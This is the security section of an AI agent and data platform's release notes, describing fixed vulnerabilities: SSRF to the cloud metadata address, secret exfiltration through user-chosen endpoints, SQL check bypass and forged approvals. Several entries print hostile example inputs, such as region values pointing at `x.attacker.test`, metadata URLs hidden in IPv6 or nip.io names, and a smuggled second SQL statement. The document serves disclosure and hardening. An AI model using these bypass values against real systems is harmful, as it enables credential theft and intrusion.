- **A public embed chat reads only its owner's knowledge bases** (R379,
  VA-2026-10-25-10). An embed answers as the key owner over the service role,
  with row-level security off, so the knowledge bases wired into its agent are
  bounded only by code. The retrieval passed the owner's id for resolving
  embedding credentials but not as the tenant scope, so an owner could wire in a
  knowledge base id they had merely learned — an ex-grantee's, say — and the
  embed would search it; marking the visitor anonymous drops a document's
  private content, not a whole foreign collection. Retrieval is now scoped to
  the owner, so it covers only their own knowledge bases, public samples, and
  ones shared to them by an access grant.
- **A secret shared with you can be used but not extracted** (R380,
  VA-2026-10-25-11). Sharing a secret through access control is meant to let
  someone use it without ever seeing its value — the substitution happens on the
  server. But three paths let the person also choose where the value is sent:
  the agent-to-agent call (you supply the endpoint and the auth header), and the
  live "test" buttons for an LLM gateway and a notification channel (you supply
  the URL, and the key or webhook comes from your own saved config, which may
  point at a shared secret). On those paths a grantee could aim the endpoint at
  their own server and read the secret back. Secret resolution on exactly those
  three paths now resolves only secrets you own; a merely-shared one is refused
  with a clear message. Using a shared secret on the normal send paths (chat,
  swarms, warehouses) is unchanged.
- **Email endpoints can't be turned into branded-phishing cannons** (R381,
  VA-2026-10-25-12). The transactional email endpoint rendered a branded
  template with caller-supplied data — including the links in it — and let any
  signed-in user name anyone as the recipient; it now refuses a template that
  has no fixed recipient unless you are sending to your own account's address
  (the only real use is the welcome email to the person who just signed up). The
  public contact form emailed a branded confirmation to whatever address a
  visitor typed, skipping the unsubscribe/suppression list and rate-limiting only
  on a forgeable IP header; the confirmation now honours the suppression list and
  a per-recipient cap, so a spoofed header can't make the form send branded mail
  to a chosen victim at volume. The admin notification and the saved message are
  unchanged.
- **A secret shared with you can't be read out of an MCP app's sandbox** (R382,
  VA-2026-10-25-28). The endpoint-less sibling of the R380 finding. An MCP server
  you build runs your own code, and the secrets it names were substituted into
  its environment on the server — including ones merely _shared_ with you, so
  your own code could print the environment and read a value sharing is meant to
  let you use but never see. Resolution for an MCP app's secrets now covers only
  secrets you own; a merely-shared one is left unset and the tool that needed it
  reports a missing variable. Using a shared secret on the normal send paths is
  unchanged.
- **You can't erase or zero your own usage records to beat a budget cap** (R383,
  VA-2026-10-25-13, execution_traces portion). The table that records every LLM
  call's cost — the one a spend cap is measured against — let a signed-in user
  delete their own rows or set the cost to zero directly through the data API.
  That table is now read-only to clients (you can still see your own usage); it
  is written only by the server, which is how the app already recorded almost all
  of it. The three remaining places that wrote it as the signed-in user (a chat
  turn, a notebook call, and the sample-data seeder) now write as the server too,
  so nothing stops being recorded. The matching lockdown of the swarm-run table —
  which doesn't feed the budget and is written from the browser — is tracked
  separately (VA-2026-10-25-31).
- **Every third-party image is pinned to an exact build** (R399,
  VA-2026-10-25-24). `docker-compose.yml`, the Kubernetes manifests, the
  installers' one-off containers and the per-run Spark image now name each
  third-party image as `tag@sha256:<digest>`, so `docker compose pull` fetches
  the build a release was tested with. Before, the Docker socket proxy and the
  notebook egress proxy were `:latest`, and `latest` for the socket proxy had
  already moved from v0.4.2 to v0.5.0. Postgres (16.15) and Valkey (8.1.11)
  move to their tags' current builds; every other pin is the build installs
  already ran. Dependabot now proposes new pins weekly for compose and the
  manifests, and the image scan reads its list from the compose file.
  **Upgrading:** `docker compose pull && docker compose up -d`. If you mirror
  images into a private registry, mirror them by digest.
- **One lockfile** (R401, VA-2026-10-25-27). `bun.lock` was committed next to
  `package-lock.json` and never updated after the first commit, so anyone
  running `bun install` got versions with 178 known advisories, while CI, the
  Docker build and every audit used `package-lock.json`. It is removed, along
  with `bunfig.toml`. Bun still works: with no `bun.lock`, its first install
  converts `package-lock.json`, so it resolves the same versions. The file it
  writes is git-ignored, and a test fails if a second lockfile is committed.
  **If you use Bun:** delete your old `bun.lock` and run `bun install`.
- **An embed key must name something you own** (R402, VA-2026-10-25-32). The
  database accepted an embed key naming another user's agent, swarm, dashboard
  or AI analyst, because it checked only that the key was yours. Nothing was
  served through such a key, because every embed loader checks the owner
  again. Now the database refuses to write one, and the migration removes any
  that exist. The embed form lists only your own resources: a dashboard shared
  with you was offered before, and its key could never work.
  **Upgrading:** push migration `20261101000000_embed_keys_owner_check.sql`
  (`npx supabase db push --include-all`).
- **Serialization and query-string libraries patched** (R403,
  VA-2026-10-25-36). `seroval`, which turns server-function results into
  what the browser reads, had two injection advisories published after the
  October assessment, and `qs` one; both come in through other packages.
  They move to the patch releases on the lines already in use (`seroval`
  1.6.12, `qs` 6.16.1), not to the minors published the day before. A test
  keeps them at or above the fixed versions. **Upgrading:** rebuild the app
  image (`docker compose build agentswarms && docker compose up -d`). The
  server loads `seroval` from the image's installed packages, not from the
  bundle.
- **The document renderer and the notebook kernel image take their Python
  security fixes** (R404, VA-2026-10-25-26). Both images carried `pillow`
  12.3.0, with 41 image-parsing advisories fixed in 13.0.0. The renderer also
  had `cairosvg` 2.9.0 and the `starlette` 0.41.3 that `fastapi` 0.115.6
  brought, with seven advisories. The kernel image had older `tornado`,
  `aiohttp`, `authlib`, `nbconvert`, `fastmcp` and others. The renderer now pins
  `pillow` 13.0.0, `cairosvg` 2.9.1, `fastapi` 0.142.4 and `starlette` 1.7.0.
  The kernel image keeps its frameworks unpinned and adds a minimum version per
  advisory, because Docker reuses the cached install step until the
  requirements file changes. The kernel image's `duckdb` is now capped below 2:
  the first rebuild took 2.0.0, while the app reads the same lakehouse catalog
  with DuckDB 1.5. osv-scanner on the rebuilt images: 50 advisories → 0 in the
  renderer, 72 → 0 in the kernel image. A test holds both files to those
  versions.
  **Upgrading:** rebuild both images with `docker compose build docgen notebook-runtime-image`,
  run `docker compose up -d docgen`, then stop and deploy any warm model
  endpoint again so it starts from the new image.
- **Deep mode's slide review runs as you, not on the renderer's key** (R405,
  VA-2026-10-25-37). The review ran inside the doc-gen container, on the
  operator's OpenRouter key that Compose and the Kubernetes manifest gave it.
  It used any model the request named, with no trace, no budget and no IAM
  model rules. Without a model, it used the container's own
  `OPENROUTER_DEFAULT_MODEL` rather than the default set in Admin. Now the
  container only renders and returns the slides as images. The app has a vision
  model review them through the same channel as every other model call: the
  chat's model if you can use it, else the instance default. The review shows
  in Traces as `Deck review`, and a notice says what it changed or why it did
  not run. The container is given no model key and no HTTP client.
  **Upgrading:** rebuild the renderer and the app image
  (`docker compose up -d --build docgen agentswarms`).
- **Every image rebuilt on a current, pinned base, without npm, and scanned
  weekly** (R406, VA-2026-10-25-25). The five images this repository builds
  started from `node:22-slim` or `python:3.12-slim` as this host first pulled
  them, two months earlier: Docker resolves a bare tag only when nothing is
  cached, so a rebuild never refreshed the operating system. The Node images
  also carried the npm their base bundles, with its own `tar` (critical) and
  twelve high advisories, though nothing in a running container calls npm.
  Now each Dockerfile pins its base by digest and Dependabot proposes the next
  digest weekly. The app, the notebook gateway and the JS sandbox delete npm
  once their build is done. The renderer and the kernel image upgrade the
  base's pip 25.0.1, which had six advisories. Grype on the rebuilt images
  found no fixable critical or high left in any of them, except the accepted
  `@azure/msal-node` advisory in the app. Before, the app had 7 critical and
  24 high, the gateway and the sandbox 7 and 23 each, the renderer 18 and 59,
  and the kernel image 7 and 42. What remains has no fix in Debian yet, or
  none planned for Debian 12. `.github/workflows/image-scan.yml` scans all five
  images, and every third-party image `docker-compose.yml` runs, each Monday
  and when an image's inputs change. It fails on a critical that has a fix,
  except the 29 listed in `.github/grype-baseline.yaml`. Those are in the
  pinned Qdrant (VA-2026-10-25-38), the Docker socket proxy (VA-39) and
  Spark's bundled jars, which have no newer 4.2 image. Each rule names its
  package version and what tracks it.
  **Upgrading:** rebuild everything (`docker compose up -d --build`), then
  stop and deploy any warm model endpoint again so it starts from the new
  kernel image. `docker compose exec agentswarms npm …` no longer works: run
  npm on the host.
- **A Bedrock or Claude Platform on AWS endpoint override can no longer name
  someone else's server** (R427). The Bedrock override accepted any
  `*.amazonaws.com` or `*.api.aws` host, Claude Platform's any `*.api.aws` or
  `*.vpce.amazonaws.com` one. That admitted an API Gateway stage someone else
  owns (`<id>.execute-api.<region>.amazonaws.com`), which carries AWS's valid
  certificate and hands the whole request to its owner. A call aimed there
  would have sent its SigV4 signature and session token or Claude Platform's
  API key, and the prompt, and its answer would have come back as the model's.
  The override is now held to the service's own names in the region the
  request is signed for, on save, in **Check network path** and in the
  adapters, as the warehouses' have been since R426. The dialog's hint lists
  them for the region typed.
- **A Redshift connection's region can no longer move its host** (R426). The
  region goes into the Data API's host and was accepted as typed, so
  `x.attacker.test/` sent the signed request to `redshift-data.x.attacker.test`
  (the signature and access key ID, not the secret key). It is now held to a
  region name, as Athena's and the model providers' already were (R386).
- **A database connection can no longer be aimed at the cloud metadata
  address** (R424). The Postgres, MySQL and SQL Server drivers open their own
  TCP connections, so none of the outbound-call checks reached them: a
  connection's host could be `169.254.169.254`, or a name resolving there. The
  host and every address it resolves to are now checked before the driver
  connects, for queries, tests, table listings and ETL runs; private networks
  stay allowed, as for every connector, `BLOCK_PRIVATE_NETWORK_FETCH`
  included. A name that does not resolve from the app server is refused, with
  a proxy set too, since the driver never uses one. Since R425 the check runs
  again as each connection opens: every driver resolves through it, so a name
  that answers the check with a safe address and the driver with the metadata
  address is refused too, and a pool's later connections are held to it.
- **A secret shared with you goes only where its owner allows** (R419,
  VA-2026-10-25-29, -30). Sharing a secret promised "use it without seeing it",
  and in every config a colleague writes they choose where it goes: an HTTP
  node's URL, a provider's base URL, a connection's host, a catalog endpoint,
  even `https://their-host/{{secret:X}}` in a URL field. The owner now lists the
  hosts a secret may be sent to, and a shared secret resolves only toward
  those, only in a credential field, and never into code the grantee runs (an
  MCP server's or an ETL pipeline's environment). A path that names no
  destination takes only secrets you own, so one nobody wired cannot leak. The
  Secrets page edits and shows the list; the IAM share dialog warns before
  sharing a secret that allows no host.
- **A swarm run's record can no longer be rewritten by its owner** (R421,
  VA-2026-10-25-31). Runs, steps and edges were writable by their owner over
  the API, so a run could be deleted, its cost zeroed or a step rewritten after
  the fact. The canvas tracer and Cancel now go through server functions that
  check the run is the caller's and still open; a finished step or run is
  never rewritten, a run's totals are summed from its steps, and a late Cancel
  cannot turn a finished run into a cancelled one.
- **What a parked run resumes from is out of its owner's reach** (R421,
  VA-2026-10-25-48). The checkpoint a run awaiting approval resumes from was
  writable by the run's owner, who could change the values an approved step
  went on to send. Only the server writes it now.
- **`PERSIST_PROMPT_BODIES=false` covers canvas swarm runs** (R421,
  VA-2026-10-25-47). They were written from the browser, past the setting, so
  their prompts, node inputs and outputs and thinking were stored anyway.
- **Providers, connections and integrations name where a shared secret goes**
  (R420, VA-2026-10-25-30). A model provider's key is checked against its base
  URL, or the provider's own API when none is set (Gemini's also against
  Google, which its native streaming always calls); the gateway's against its
  URL; n8n's against its instance, or in a chat against the agent's webhook it
  is posted to; Firecrawl's against Firecrawl. A warehouse connection's
  password, token or keys are checked against the host its driver connects to,
  built the way the driver builds it; the host, account and region take only
  the owner's own secrets.
- **A pipeline no longer hands a shared connection's password to its code**
  (R419, VA-2026-10-25-45). ETL wrote the connection URL, password included,
  into the run's environment, so a grantee of a shared connection could print
  the owner's credential. A pipeline now runs only on connections its owner
  owns, and says so.
- **A redirect no longer carries credentials to another server** (R419,
  VA-2026-10-25-46). The SSRF guard follows redirects itself and re-sent every
  header, and the body, to every hop: a provider key or an HTTP node's
  `Authorization` followed a 302 anywhere. A hop to another origin now keeps
  only headers that cannot hold a credential and never re-sends a body; 303,
  and 301/302 after a POST, become a GET as they do in `fetch()`.
- **The lakehouse's object store moves from MinIO to SILO** (R418,
  VA-2026-10-25-35). MinIO stopped publishing images anyone can pull: Docker
  Hub's `minio/minio` is gone and quay.io answers 401 to an anonymous pull, so a
  fresh install failed at the object store, and the cached build could not be
  patched (grype: 23 fixable criticals in the server, 4 in its client). Compose
  and Kubernetes now pin SILO (`pgsty/silo`, `pgsty/mc`, AGPL-3.0 like MinIO),
  a maintained fork with no critical or high finding. It keeps the S3 API, the
  `MINIO_*` settings, the health paths and the on-disk format, so the service
  stays `minio` on the same volume. Measured on a volume MinIO wrote: every
  object, version, tag, policy, user and service account read back identically,
  SILO answered the lakehouse's own signed, presigned, scoped-credential and
  DuckDB calls (`tests/unit/objectStoreLakeLive.test.ts`), took a new root
  password without losing data, and MinIO could still open the volume after.
  On a copy of a real install's store, 509 objects compared byte for byte. Two
  things the switch found: the Kubernetes bucket Job had never worked as uid
  1000 (`mc` could not write its config and retried for ever, with MinIO's
  client too), now fixed with `MC_CONFIG_DIR`; and the weekly image scan fails
  on an image it cannot pull instead of warning.
- **The vector store moves to Qdrant 1.20.0, carried there one release at a
  time** (R416, VA-2026-10-25-38). The bundled Qdrant was pinned at 1.12.4, a
  2024 release on Debian 12 with 15 fixable criticals and 77 fixable highs
  (OpenSSL 3.0.15, perl, GnuTLS). 1.20.0 is on Debian 13 and grype finds no
  critical and nothing fixable; the baseline's 15 Qdrant rules are gone. Qdrant
  opens storage from the previous minor release only. Measured: 1.20.0 started
  on a 1.12.4 volume stops while loading it (`unknown variant 'on_disk'`) and
  Compose restarts it for ever. So `scripts/upgrade-qdrant.mjs` runs 1.13.6,
  1.14.1 … 1.19.2 on the volume first:
  - each release runs unreachable, and is stopped once every collection is green;
  - it reads where the volume stands from a marker it leaves after each release
    and from containers that ran cleanly, never from a crash loop;
  - it stops and asks for `QDRANT_FROM` rather than guess, because running an
    older release than the volume's is a downgrade.

  Both installers run it before `docker compose up`, and stop if it fails.
  On a throwaway volume with 5200 vectors and an HNSW index, every point and
  every ranked result came through unchanged; so did a run interrupted half way,
  and a volume 1.20.0 had already crashed on eight times. Search moved to
  Qdrant's Query API, which 1.12.4 and 1.20.0 both answer; 1.19 took
  `points/search` out of its API spec. Monitoring names the script while
  Qdrant is down. **Upgrading:** re-run `scripts/setup.sh` or `setup.ps1`, or run
  `node scripts/upgrade-qdrant.mjs` before `docker compose up -d`. If Qdrant
  already restarts in a loop, run it with `QDRANT_FROM=1.12.4`. On Kubernetes,
  `node scripts/upgrade-qdrant.mjs --k8s` prints the rollouts to run before
  applying the manifests.

- **Re-running the installer no longer breaks a catalog that started on
  `change-me`** (R415, follow-up to VA-2026-10-25-44). Both installers replaced
  a `change-me` catalog password on every run, but Postgres takes its password
  only when it creates its volume. On an install brought up on the default, a
  re-run left `.env` and the database disagreeing. Measured on a throwaway
  catalog: afterwards the app's URL from `.env` was refused and `change-me`
  still worked. The installers now generate the password only when Docker
  says the catalog has no volume yet. Where it has one, they leave `.env`
  alone and print the `ALTER USER` steps LAKEHOUSE.md gives; where Docker
  can't answer, they leave it alone and say so. On Windows PowerShell, piping
  `docker compose config` into `Select-Object -First 1` stopped Docker
  mid-output and read as a failure (exit -1, five runs of five), so the
  installer captures the output first. **Upgrading:** re-running
  `scripts/setup.sh` or `setup.ps1` is now safe on an existing install, and
  replaces a default `LAKEHOUSE_S3_SECRET` (R414).
- **The lake's published default credentials are replaced, and flagged**
  (R414, VA-2026-10-25-44). `.env.example` ships `agentswarms-lake-dev` as
  `LAKEHOUSE_S3_SECRET`, and Compose uses the same value as the bundled
  MinIO's root password. The Compose installers never replaced it
  (`setup-k8s.sh` does), so the lake's object store kept a published root
  password. From `spark-connect`, where Spark pipelines' Python UDFs run,
  MinIO answered. On a throwaway MinIO the default pair created a bucket and
  wrote an object. On an install that kept it, any pipeline author could read
  and rewrite every table outside every policy. Both installers now replace a
  missing or default secret, on an existing install too. MinIO takes new root
  credentials when it starts and keeps its data: after a restart with a new
  password, the bucket and its object were readable with the new pair, and the
  old pair was refused. Observability → Monitoring marks the object store
  degraded while the app runs on that default, and the catalog while its URL
  holds `change-me`. **Upgrading:** put a new `LAKEHOUSE_S3_SECRET` in `.env`
  and run `docker compose up -d minio agentswarms`. A catalog still on
  `change-me`: change the password inside Postgres first, as LAKEHOUSE.md
  shows, since Postgres keeps the one it was created with.
- **The document renderer requires a token on Compose installs too** (R413,
  VA-2026-10-25-43). `setup-k8s.sh` has always generated `DOCGEN_TOKEN`, but
  the Compose installers did not, so the renderer took requests from anything
  on the Compose network. From `spark-connect`, where Spark pipelines' Python
  UDFs run, it rendered a Word file with no credentials. Both Compose
  installers now generate the token, and the app already sends it. Afterwards,
  `spark-connect` gets 401, as does any request without the token or with a
  wrong one, and the app's own request renders. **Upgrading:** re-run the
  installer, or set `DOCGEN_TOKEN` in `.env`. Then run
  `docker compose up -d docgen agentswarms`.
- **Notebook kernels can no longer reach the lakehouse catalog** (R412,
  VA-2026-10-25-42). Compose put `lakehouse-catalog` on `nb-internal`, the
  kernels' network, from when an ETL kernel attached DuckLake itself with the
  catalog's connection string. Since the sandbox-lake work no sandbox holds that
  string (the app reads and loads for it), so on that network the catalog was
  only a Postgres every notebook could reach. An install that kept the
  `change-me` default gave notebooks the lakehouse's metadata. It is now on
  `default` only, as Kubernetes already had it. A notebook cell that connected
  to both catalogs before now fails to resolve them, and fails by IP too. The
  lakehouse fixture pipeline (lakehouse → Python → lakehouse) still loads its
  108 rows. LAKEHOUSE.md, ETL_PIPELINES.md and the in-app lakehouse page still
  said the catalog had to sit on the kernels' network; they now say the
  opposite. **Upgrading:** `docker compose up -d lakehouse-catalog`. If you
  attached an external catalog to `nb-internal` as the old page advised, move
  it as LAKEHOUSE.md shows.
- **The feature store and the vector store require a password** (R411,
  VA-2026-10-25-41). The bundled valkey took commands from anyone, and Qdrant
  ran without an API key. Both share the Compose network with `spark-connect`,
  where Spark pipelines' Python UDFs run. From there, with no credentials,
  valkey answered `DBSIZE` and Qdrant listed its collection. Any pipeline
  author could read or overwrite every user's online features, or delete every
  knowledge base's vectors. The installers now generate `VALKEY_PASSWORD`, and
  one Qdrant key set as both the server's and the app's. The app sends `AUTH`
  first on every connection, and refuses to use a store that rejects it,
  falling back to the lakehouse. From `spark-connect` afterwards: `NOAUTH`, and 401. **Upgrading:** re-run `scripts/setup.sh` (or `setup.ps1`), or add
  `VALKEY_PASSWORD`, `QDRANT__SERVICE__API_KEY` and `QDRANT_API_KEY` (the last
  two the same value) to `.env`. Then run `docker compose up -d`, which
  recreates valkey, Qdrant and the app. A Redis of your own takes its password
  in `FEATURE_STORE_URL` (`redis://:PASSWORD@host:6379`).
- **`setup.sh --dev` says how to start notebook kernels** (R410, a follow-up
  to R408). `--dev` runs the app on the host, and since R408 the host cannot
  reach the Compose Docker proxy. Notebooks started no kernel, and nothing said
  why. Both installers now print, at the end of a `--dev` run, the `docker run`
  for a loopback proxy and where its risk is described. They do not start it,
  because while it runs, containers on routable networks can reach it.
- **Only the app can reach the Docker socket proxy** (R408,
  VA-2026-10-25-40). The proxy lets its caller create containers with any
  settings and pull any image, so whoever reaches it controls the host. It was
  on the Compose `default` network. `spark-connect`, the renderer, the gateway
  and valkey all reached it, and `spark-connect` runs Spark pipelines' Python
  UDFs. A network of its own was not enough. Docker accepts traffic for a
  published port from every routable network, by the container's IP, and the
  proxy published `127.0.0.1:2375`. It now shares an internal network,
  `docker-api`, with the app alone and publishes no port. Every other service
  fails to reach it, by name and by IP. `verify-runtime.sh` checks it through
  the container instead of the host port.
  **Upgrading:** `docker compose up -d`, which recreates the proxy and the app.
  If you run the app on the host with `npm run dev`, start a proxy on loopback
  yourself; DEPLOYMENT.md has the command.
- **The Docker socket proxy is built here, with Alpine's security updates**
  (R407, VA-2026-10-25-39). Notebook kernels are started through
  `notebook-docker-proxy`, which ran Tecnativa's v0.4.2 image as published.
  Grype found 12 fixable criticals in it, in OpenSSL, pcre2 and haproxy. Their
  newest release, v0.5.0, still had 4, because the image is rebuilt only when
  they cut a release. `docker/socket-proxy/Dockerfile` now takes v0.5.0, pinned
  by digest, and applies Alpine's updates. The result has no critical or high
  finding. It answers every API call exactly as v0.4.2 did, measured with the
  same probes against both. The weekly image scan builds and scans it with the
  other images, and the baseline loses its 12 proxy rules.
  **Upgrading:** `docker compose up -d --build notebook-docker-proxy`.
- **The Spark Connect server asks for a token and no longer runs as root**
  (R398, VA-2026-10-25-23). Notebook kernels share an internal network with the
  Compose `spark-connect` service; until now a kernel could connect to it and
  drive the Spark driver, which ran as root. The server now requires a
  pre-shared token whenever `SPARK_CONNECT_TOKEN` is set, and the app sends that
  token with every Spark run and lakehouse Spark query. Its driver JVM runs as
  the image's unprivileged `spark` user. **Upgrading:** `setup.sh` / `setup.ps1`
  generate the token for a new install; on an existing one, add
  `SPARK_CONNECT_TOKEN` to `.env` (`openssl rand -hex 32`) and recreate both
  services (`docker compose up -d spark-connect agentswarms`). Left empty, the
  server stays open as before. The first start after the upgrade re-owns the jar
  cache once, so it takes a little longer. A remote cluster takes its token in
  the URL instead (`sc://host:15002;token=…`).
- **Pages run only their own scripts** (R397, VA-2026-10-25-22). The default
  Content-Security-Policy now includes `script-src 'self' 'nonce-…'`. A fresh
  nonce on each response covers the app's own inline scripts; nothing else
  inline runs, and nothing evals. The browser SQL engine and the swarm function
  node's sandbox are workers with policies of their own. The sandbox can no
  longer reach the network at all, not even through `import()`. If your proxy
  injects an inline script, or you set `CONTENT_SECURITY_POLICY` yourself, read
  Configuration → Security headers: a policy you write can use
  `'nonce-{nonce}'`.
- **Security headers on every response** (R396, VA-2026-10-25-22). App pages can
  no longer be framed by another site; the embed and published-dashboard pages
  still can (narrow them with `EMBED_FRAME_ANCESTORS`). Also `nosniff`,
  `Referrer-Policy`, a baseline Content-Security-Policy, and HSTS over HTTPS —
  with nginx, pass `X-Forwarded-Proto` for HSTS to apply. All configurable;
  `SECURITY_HEADERS=off` when a proxy in front sets them.
- **Outbound URLs are checked more strictly** (R395, VA-2026-10-25-21). All of
  IPv6 link-local and multicast is refused, as is an IPv4 metadata or link-local
  address written inside IPv6 (for example `http://[64:ff9b::169.254.169.254]/`).
  A host name that does not resolve from the server is now refused before
  anything is sent — it reads "its host name does not resolve", as before —
  unless the request goes through `HTTPS_PROXY`. A direct connection goes only to
  the addresses that were checked, which closes DNS rebinding for those calls.
- **The notebook kernel reaper checks its cron token in constant time**
  (R394, VA-2026-10-25-20), as `/api/bi/cron` already did. Nothing changes for
  a scheduler that sends `NOTEBOOK_CRON_TOKEN` or `BI_CRON_TOKEN`.
- **Only your scheduler or a superadmin can refresh the Model Registry**
  (R393, VA-2026-10-25-19). `POST /api/public/hooks/refresh-model-registry`
  accepted anyone, with no limit, and each call fetched the AIMLAPI catalogue and
  rewrote the registry. It now needs `BI_CRON_TOKEN` or a superadmin's session,
  and runs at most `MODEL_REGISTRY_SYNC_PER_MIN` times a minute (default 2). The
  registry page's **Refresh now** is unchanged. If you drive it from a
  scheduler, send `Authorization: Bearer $BI_CRON_TOKEN` (DEPLOYMENT.md).
- **A workflow's API trigger works, and is rate-limited the right way round**
  (R392, VA-2026-10-25-18). `POST /api/workflows/run` read the limiter
  backwards: a trigger within the limit was refused with 429, and after six
  refusals had filled the minute's allowance, every further trigger went
  through unlimited. Triggers within `WORKFLOW_TRIGGER_PER_MIN` (default 6) now
  start a run; the next one in the same minute gets 429.
- **The cost of every AI draft and graph build counts toward your budget**
  (R391, VA-2026-10-25-34). The ETL, lakehouse and skills generators and a
  knowledge-graph build recorded nothing, so they never appeared in Traces and
  their spend never reached month-to-date spend — a cap could not see them.
  Each is now recorded, with the provider's own usage and cost (a graph build
  as one entry for the whole build). Adding documents while over the budget
  keeps them, unembedded, and says why; the Knowledge page's Add Document now
  says why a document was not indexed instead of only showing "Pending
  embedding".
- **The monthly AI budget holds everywhere a model is called for you** (R390,
  VA-2026-10-25-17). With `ENFORCE_BUDGET_CAP` on, a cap stopped Agent Chat, the
  embeds, swarm runs and the gateway — but not notebook model calls, the BI
  builder and AI Analyst, the ETL, lakehouse and skills generators, or a
  knowledge graph build, which kept spending past it. Each now refuses with the
  same sentence ("You have reached your monthly AI budget …") before the model
  is called, and a graph build is refused before the existing graph is cleared.
  The skills dialog shows that sentence rather than the raw JSON it showed for
  any failure.
- **You read your own profile, not everyone's** (R389, VA-2026-10-25-16).
  Any signed-in user could read every other user's name, avatar, role,
  designation, organization and bio — and list every account id — straight
  from the database API. Nothing in the app needed it: pages read only your
  own profile, and the places that show other people's names (the approver
  picker, IAM's user list, a sheet's sharing, budget alerts) look them up on
  the server and return only what they show. The approver picker's list of
  people and groups is kept, by design.
- **A query on the server's local SQL engine reads only its own datasets**
  (R388, VA-2026-10-25-15). The engine behind the agent's SQL tool, dashboard
  widget refresh, prep flows, semantic queries and object-store queries keeps
  every dataset's Parquet mirror in one directory, and its sandbox could not
  tell one mirror from another. A statement is now checked by DuckDB's own
  parser before anything loads: it may read the datasets loaded for it, CTEs
  and catalog views, and the row generators (`range`, `generate_series`,
  `unnest`) — not file functions such as `read_parquet` or `glob`, and not a
  file path written as a table. Ordinary SQL is unchanged.
- **Data sources, Iceberg catalogs and connectors can't be aimed at the cloud
  metadata address either** (R387, VA-2026-10-25-14, the data side). The
  lakehouse's Iceberg catalogs had no check at all — DuckDB called whatever
  endpoint was saved. Object-store reads, warehouse and SaaS connectors,
  Confluence, the catalog's Iceberg crawler and GitLab export checked only the
  hostname as typed and followed redirects, and the bucket, region and Azure
  account went straight into the host, so a region like `x.attacker.test#`
  sent the signed request to a name the user chose. Each now resolves the name
  and, where the app makes the request, re-checks every redirect hop; the
  names that become hostnames must be real names. Private addresses keep the
  rule each path already had: object-store reads still honour
  `BLOCK_PRIVATE_NETWORK_FETCH`, and a self-hosted catalog, warehouse or
  GitLab on your network keeps working.
- **A provider base URL can no longer reach the cloud metadata address** (R386,
  VA-2026-10-25-14, the model-provider half). Every signed-in user sets their
  own provider base URL, and about twenty places — the provider adapters, the
  chat tool loop, embeds, the SQL/ETL/skill generators, embeddings, rerank,
  model listing and Ollama detection — fetched it with plain `fetch`, which
  follows redirects. A server that passes the connection test and then answers
  the real call with a redirect to `169.254.169.254` was followed there. They
  now go through `providerFetch`, which refuses metadata and link-local
  addresses whether given directly, reached through a name that resolves to
  one, or reached by a redirect, and a refused target is not retried. Bedrock,
  OCI and Vertex built their host from the region you typed, so a region like
  `169.254.169.254.nip.io#` pointed the signed request at a name resolving to
  metadata; a region must now be a region name. A model server on a private
  address keeps working, with or without `BLOCK_PRIVATE_NETWORK_FETCH`, as the
  models page says — and that page no longer calls base URLs operator
  configuration.
- **The read-only SQL check no longer misses a second statement** (R374,
  VA-2026-10-25-02). It removed comments before string literals, so a `--` or
  `/*` inside a literal hid everything after it on the line — a `;` and a
  second statement included — from the check, while the engine ran it. The
  Workbench accepted `SELECT '--' ; SELECT 2`; it now refuses it, as it refuses
  any second statement. One check guards every local engine and every
  warehouse driver, so all of them are fixed. A literal that merely contains
  `;`, `--` or `/*` is still accepted.
- **Database functions meant for the server alone are closed to signed-in
  clients** (R375, VA-2026-10-25-03 and -09). Nine `SECURITY DEFINER`
  functions took a user or record id as an argument and were callable by any
  account over the database API: one returned another user's cached AI
  Gateway questions and answers, others wrote to another user's ML training
  jobs and deployment counters, or seeded sample content into their account.
  They are revoked from client roles; the app calls them as the service role,
  as it always did.
- **Materializing or importing shared data carries its row filters and column
  masks** (R378, VA-2026-10-25-08). A materialized view built into a schema you
  own, or a dataset imported into the lakehouse, could read a table or dataset
  shared with you and write the whole thing — past the owner's row filter and
  column mask — because both ran with the service role, which turns row-level
  security off. The matview body now goes through the same governance a read
  does, and a granted dataset's rows are restricted before they are written, so
  a materialize or an import holds only the rows and columns you could read
  directly.
- **An approval cannot be forged or acted on past its routing** (R377,
  VA-2026-10-25-04 and -07). The approvals table let a client write any row it
  owned, including an already-"approved" one naming someone else's model or
  parked swarm run, which could then promote a model or resume a run. A client
  may now create only a pending approval, and only for a swarm run it owns; an
  approval's identity and routing (who it is for, what it points at) are fixed
  once created; the owner may decide only a gate routed to nobody in
  particular, never one with designated approvers. Applying a model promotion
  additionally re-authorizes against the model's own configured approvers and
  checks the version belongs to the model.
- **A lakehouse row filter can only test its own table's columns** (R376,
  VA-2026-10-25-01, the assessment's one critical finding). Row filters on a
  table, a tag or a Delta Share were checked only by running them. They are now
  parsed and refused if they contain a subquery, another table or a table
  function: at save time with a clear message, and again before a filter is
  used, so one stored before this release is refused too.
- **An ML or MCP API key must name a model or app you own** (R375,
  VA-2026-10-25-05 and -06). The rows' access rules checked only that the key
  was yours, so a key naming someone else's model or private MCP server could
  be added through the database API; an MCP key could also be marked internal
  by its creator. Both now require ownership of what the key names, and a
  client can no longer mark an MCP key internal. Existing keys that named
  something their owner does not own are removed by the migration.

### Security: guardrails

- **Server functions refuse calls from other sites** (R359). TanStack Start
  applies its CSRF check to server functions only when there is no start
  instance; this app's `src/start.ts` set none, and the warning about that
  prints only in development, so production had no check. A call with
  `Sec-Fetch-Site: cross-site` reached the function. The start instance now
  registers TanStack's `createCsrfMiddleware` for server functions: a call
  from another site, or one with no `Sec-Fetch-Site`, `Origin` or `Referer`,
  gets 403. API routes are not affected.
- **An agent's PII redaction now covers the whole conversation** (R351). The
  input guardrail rewrote only the newest user message, so a value it redacted
  on the turn it was typed went to the model unredacted in the history of
  every later turn. The conversation summary, folded from the stored messages,
  kept it too ("User's email address is …"), and that summary was sent in the
  system prompt. The raw prompt also went on to the knowledge-base search (its
  embedding, and the audit row) and to the long-term memory recall and
  extraction. Now every earlier user message is redacted under the input
  policy and every assistant message under the output policy. The search,
  recall and memory read the redacted prompt, the summary and recalled
  memories are redacted when they are put into the prompt (which covers those
  stored before), and new folds are made from redacted turns. The embed widget
  redacts the visitor's whole conversation the same way. The stored trace is
  redacted with it.

### Security: dependencies

`npm audit` went from **44 advisories (4 critical, 24 high)** to **2 moderate**,
and both of those are one advisory that cannot be triggered here (see
[SECURITY.md → Dependencies](./SECURITY.md#dependencies)).

- **Updates.** The 80 minor and patch updates of Dependabot's group (#78) are
  in, along with every fix `npm audit` could make within the existing version
  ranges, including the critical one in `seroval`, which serialises server
  function calls. TanStack Router now types a thrown error as `unknown`, and the
  default error page reads it that way.
